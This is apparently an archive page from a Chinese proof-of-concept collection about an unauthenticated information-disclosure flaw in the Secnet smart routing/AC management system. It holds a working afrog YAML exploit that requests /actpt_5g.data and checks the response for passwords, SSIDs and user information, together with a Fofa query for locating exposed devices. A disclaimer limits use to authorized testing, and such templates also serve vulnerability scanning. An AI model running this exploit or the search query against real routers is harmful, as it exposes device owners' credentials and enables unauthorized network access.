---
title: 'secnet-router-actpt-5g-data-disclosure: Secnet 智能路由系统 actpt_5g.data 信息泄露'
cve: ''
severity: 高危
type: ''
vendor: ''
product: secnet router
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secnet-router-actpt-5g-data-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/9ixzEax8IAVcb-rxTwrkXRYNkmasyq4E8j3W5IihIHs9dP9scexWydW6c0HK3ixFZZNBMz8NdGuXNqrA4zqG4sc7iI9kMkAeQacBJEQYb1Verukj0K4OVVoWduOv2sDFi_STWJYQgYWIKGFe_YS5
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/Secnet%E5%AE%89%E7%BD%91%E6%99%BA%E8%83%BDAC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/Secnet%E5%AE%89%E7%BD%91%20%E6%99%BA%E8%83%BDAC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20actpt_5g%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://cn-sec.com/archives/2288309.html
- https://blog.csdn.net/2301_81383433/article/details/146711276
- https://cn-sec.com/archives/3614029.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/Secnet%E5%AE%89%E7%BD%91%E6%99%BA%E8%83%BDAC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/Secnet%E5%AE%89%E7%BD%91%20%E6%99%BA%E8%83%BDAC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20actpt_5g%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://github.com/gobysec/GobyVuls/blob/master/secnet_Intelligent_Router_actpt_5g.data_Infoleakage.md
- https://s4e.io/tools/secnet-intelligent-routing-system-security-misconfiguration-scanner
- https://devpress.csdn.net/v1/article/detail/130648284
- https://github.com/adminlove520/pocWiki/blob/main/Secnet%E5%AE%89%E7%BD%91%20%E6%99%BA%E8%83%BDAC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20actpt_5g%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
---

# secnet-router-actpt-5g-data-disclosure: Secnet 智能路由系统 actpt_5g.data 信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9ixzEax8IAVcb-rxTwrkXRYNkmasyq4E8j3W5IihIHs9dP9scexWydW6c0HK3ixFZZNBMz8NdGuXNqrA4zqG4sc7iI9kMkAeQacBJEQYb1Verukj0K4OVVoWduOv2sDFi_STWJYQgYWIKGFe_YS5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：secnet router
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

secnet安网智能AC管理系统是广州安网通信技术有限公司（简称“安网通信”）的无线AP管理系统。secnet安网智能AC管理系统存在信息漏洞，攻击者可利用该漏洞获取敏感信息。Fofa: title="安网-智能路由系统" || header="HTTPD_ac 1.0"

## PoC

```yaml
id: secnet-router-actpt-5g-data-disclosure

info:
  name: Secnet 智能路由系统 actpt_5g.data 信息泄露
  author: zan8in
  severity: high
  verified: true
  description: |-
    secnet安网智能AC管理系统是广州安网通信技术有限公司（简称“安网通信”）的无线AP管理系统。secnet安网智能AC管理系统存在信息漏洞，攻击者可利用该漏洞获取敏感信息。
    Fofa: title="安网-智能路由系统" || header="HTTPD_ac 1.0"
  reference:
    - https://mp.weixin.qq.com/s/lNlI5ZtUJG50ipS0WfytUw
  tags: secnet,actpt_5g
  created: 2023/11/28

rules:
  r0:
    request:
      method: GET
      path: /actpt_5g.data
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'ap_info') && 
      response.body.bcontains(b'passwd') && 
      response.body.bcontains(b'ssids') &&
      response.body.bcontains(b'user_info')
expression: r0()
```

独立文件：[`pocs/2025/2025_secnet-router-actpt-5g-data-disclosure-secnet-智能路由系统-actpt-5g-data-信息泄露.yaml`](../../pocs/2025/2025_secnet-router-actpt-5g-data-disclosure-secnet-智能路由系统-actpt-5g-data-信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secnet-router-actpt-5g-data-disclosure.yaml
- https://github.com/Sec-Fork/POC-20250106/blob/main/Secnet%E5%AE%89%E7%BD%91%E6%99%BA%E8%83%BDAC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/Secnet%E5%AE%89%E7%BD%91%20%E6%99%BA%E8%83%BDAC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20actpt_5g%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://cn-sec.com/archives/2288309.html
- https://blog.csdn.net/2301_81383433/article/details/146711276
- https://cn-sec.com/archives/3614029.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/Secnet%E5%AE%89%E7%BD%91%E6%99%BA%E8%83%BDAC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/Secnet%E5%AE%89%E7%BD%91%20%E6%99%BA%E8%83%BDAC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20actpt_5g%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://github.com/gobysec/GobyVuls/blob/master/secnet_Intelligent_Router_actpt_5g.data_Infoleakage.md
- https://s4e.io/tools/secnet-intelligent-routing-system-security-misconfiguration-scanner
- https://devpress.csdn.net/v1/article/detail/130648284
- https://github.com/adminlove520/pocWiki/blob/main/Secnet%E5%AE%89%E7%BD%91%20%E6%99%BA%E8%83%BDAC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20actpt_5g%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
